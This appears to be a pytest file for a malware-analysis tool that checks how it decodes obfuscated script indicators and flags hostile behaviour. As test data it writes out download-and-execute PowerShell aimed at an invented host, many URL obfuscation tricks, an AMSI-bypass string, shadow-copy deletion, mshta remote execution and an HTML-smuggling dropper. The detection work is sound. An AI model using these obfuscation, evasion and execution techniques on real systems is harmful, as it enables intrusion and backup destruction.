"""slk/script_x.py: hidden text, indicators, behaviour, offsets, and ordinary code that must stay quiet. All addresses are invented."""
import base64, gzip, os
import pytest
from slk import filetype as ft, pipeline, report, script_x

U = 'http://files.evil-host.buzz/a.bin'
b64 = lambda s: base64.b64encode(s.encode('utf-16le')).decode()
what = lambda a: {f['what'] for f in a['findings']}


@pytest.mark.parametrize('fmt, src, how', [
    (ft.PS, f"iwr '{U}' -OutFile x", 'download'), (ft.PS, f"$u='{U}'\n$c.DownloadFile($u,'x')", 'download'), (ft.PS, f"$home='{U}'", 'plain'),
    (ft.PS, "$u='http://files.evil'+'-host.bu'+'zz/a.bin'", 'decoded'), (ft.VBS, 'u = "http://fil" & "es.evil-host" & _\r\n "." & "buzz/a.bin"', 'decoded'),
    (ft.PS, '$u="{1}{0}{2}" -f \'://files.evil-host\',\'http\',\'.buzz/a.bin\'', 'decoded'), (ft.PS, f"$u='{U.replace('e', 'QQ')}'.Replace('QQ','e')", 'decoded'),
    (ft.PS, f"$u=('{U.replace('e', 'QQ')}' -replace 'QQ','e')", 'decoded'), (ft.PS, f"$u='{U[::-1]}'", 'decoded'), (ft.JS, f'u=String.fromCharCode({",".join(str(ord(c)) for c in U)});', 'decoded'),
    (ft.VBS, 'u=' + '&'.join(f'Chr({ord(c)})' for c in U), 'decoded'), (ft.VBS, 'u=' + ' & '.join(f'ChrW(&H{ord(c):x})' for c in U), 'decoded'), (ft.PS, '+'.join(f'[char]0x{ord(c):x}' for c in U), 'decoded'),
    (ft.JS, 'u="' + ''.join(f'\\x{ord(c):02x}' for c in U) + '"', 'decoded'), (ft.PS, f"$e='{b64('xx ' + U + ' yy')}'", 'decoded'), (ft.PS, f"$e='{base64.b64encode(gzip.compress(('echo ' + U).encode())).decode()}'", 'decoded'),
    (ft.BAT, 'powershell -enc ' + b64(f"$x='{b64('echo ' + U)}'"), 'decoded'), (ft.BAT, f'c^ur^l -o x {U}', 'download')])
def test_finds_the_address(fmt, src, how):
    a = script_x.analyze(src.encode(), fmt)
    assert [(i['value'], i['how']) for i in a['iocs'] if i['kind'] == 'url'] == [(U, how)]


@pytest.mark.parametrize('enc, bom', [('latin-1', b''), ('utf-8', b'\xef\xbb\xbf'), ('utf-16le', b'\xff\xfe'), ('utf-16le', b'')])
def test_offsets_point_into_the_file(enc, bom):
    src = ("# note\n$a='x'+'y'+'z'\n" + f"iwr '{U}' | iex\n")
    raw = bom + src.encode(enc); a = script_x.analyze(raw, ft.PS, base=0x100)
    assert raw[a['iocs'][0]['offset'] - 0x100:].startswith(U.encode(enc))
    f = next(f for f in a['findings'] if 'runs it' in f['what'])
    assert f['strength'] == 'strong' and raw[int(f['where'].split()[-1], 16) - 0x100:].startswith('iwr'.encode(enc))


def test_offsets_after_multibyte_text():
    raw = ('# 說明文字\n$u="' + U + '"').encode(); assert raw[script_x.analyze(raw, ft.PS)['iocs'][0]['offset']:].startswith(b'http')


@pytest.mark.parametrize('fmt, src, want', [
    (ft.PS, "[Ref].Assembly.GetType('System.Management.Automation.Am'+'siUt'+'ils')", 'switches off or avoids malware protection'), (ft.PS, '[System.Reflection.Assembly]::Load($bytes)', 'loads a program straight into memory'),
    (ft.BAT, 'vssadmin delete shadows /all /quiet', 'deletes backup copies'), (ft.BAT, 'start "" mshta https://x.buzz/a', 'uses a Windows tool to run remote code'), (ft.BAT, 'powershell -w hidden -e ' + 'QUJD' * 20, 'runs hidden, encoded PowerShell'),
    (ft.BAT, 'schtasks /create /tn x /tr y', 'starts with Windows'), (ft.JS, 'var s=new ActiveXObject("WScript.Shell"); s.Run("x", 0);', 'runs programs with a hidden window'), (ft.BAT, 'certutil -decode a.txt b.exe', 'decodes a file with a Windows tool')])
def test_behaviour(fmt, src, want): assert want in what(script_x.analyze(src.encode(), fmt))


@pytest.mark.parametrize('fmt, src', [
    (ft.JS, 'window.top = this.me; eval(x); curl(1); child.exec("ls"); import a from "lodash.top"'), (ft.PS, 'Get-ChildItem | Where-Object { $_.Name -eq "a" }\n[Reflection.Assembly]::LoadWithPartialName("System.Windows.Forms")'),
    (ft.PS, "$u='https%3A%2F%2Fvendor-site.buzz%2Fa'\nStart-Job {}"), (ft.HTML, '<html><script src="jquery.js"></script><p>Start-Process and mshta https: are words</p></html>'), (ft.VBS, 'MsgBox "hello"'), (ft.PY, 'print("hi")')])
def test_ordinary_code_is_quiet(fmt, src):
    a = script_x.analyze(src.encode(), fmt); assert not a['findings'] and not [i for i in a['iocs'] if i['kind'] == 'domain' and i['value'] != 'lodash.top']


def test_program_inside_a_script(fx64, tmp_path):
    """HTML smuggling: the carried program is taken out and analysed like any other file."""
    page = '<html><script>var b=atob("' + base64.b64encode(fx64.data).decode() + '");var l=document.createElement("a");l.href=URL.createObjectURL(new Blob([b]));l.download="x.exe";l.click()</script></html>'
    (tmp_path / 'mail.html').write_text(page)
    res = pipeline.run_case(str(tmp_path / 'mail.html'), str(tmp_path / 'o'))
    assert {'carries a program or archive as text', 'builds a hidden file in the browser (HTML smuggling)'} <= what(res['docs'][0])
    page_rec, prog = res['files']
    assert prog['type'] == 'dll' and open(prog['path'], 'rb').read() == fx64.data and page_rec['contains'] == [prog['sha256']] and prog['origin'] == f'mail.html:{page.index("TVo") :#x}'
    md = report.report_md(res); assert '## Behaviour' in md and 'HTML smuggling' in md and 'HTML page' in md


def test_case_outputs(tmp_path):
    (tmp_path / 'c').mkdir(); (tmp_path / 'c' / 'a.vbs').write_text('u = "http://files.evil" & "-host.buzz/a.bin"')
    out = str(tmp_path / 'o'); res = pipeline.run_case(str(tmp_path / 'c'), out); report.write_report(res, out)
    row = next(r for r in report.config_rows(res) if r['kind'] == 'url')
    assert row['value'] == U and row['found_in'] == report.HIDDEN and row['source'] == 'a.vbs file offset 0x4'
    assert U in open(res['docs'][0]['decoded'], encoding='utf-8').read() and U in open(os.path.join(out, 'iocs.csv'), encoding='utf-8').read()


def test_hostile_sizes_stay_fast():
    for src in ('"a"+' * 100_000, "'" * 200_000, 'Chr(65)&' * 50_000, '{0}' * 50_000, 'A' * 3_000_000, '(' * 200_000, '\\x41' * 200_000):
        for f in (ft.PS, ft.VBS, ft.HTML): script_x.analyze(src.encode(), f)


def test_too_long_is_said():
    a = script_x.analyze(b'# x\n' * 1_100_000, ft.PS); assert any('only the first' in f['what'] for f in a['findings'])


def test_same_names_do_not_overwrite(tmp_path, fx64):
    for n, pad in (('a.js', b''), ('a.html', b'\0' * 8)): (tmp_path / n).write_text('var b="' + base64.b64encode(fx64.data + pad).decode() + '"')
    res = pipeline.run_case(str(tmp_path), str(tmp_path / 'o')); kids = [f for f in res['files'] if f.get('origin')]
    assert len({f['path'] for f in kids}) == 2 and all(pipeline._hashes(open(f['path'], 'rb').read())['sha256'] == f['sha256'] for f in kids)


def test_picture_in_a_style_sheet_is_not_hidden_text():
    svg = base64.b64encode(b'<svg xmlns="http://www.w3.org/2000/svg" width="1" height="1"></svg>').decode()
    assert not script_x.analyze(f'a {{ background: url(data:image/svg+xml;base64,{svg}) }}'.encode(), ft.TEXT)['findings']
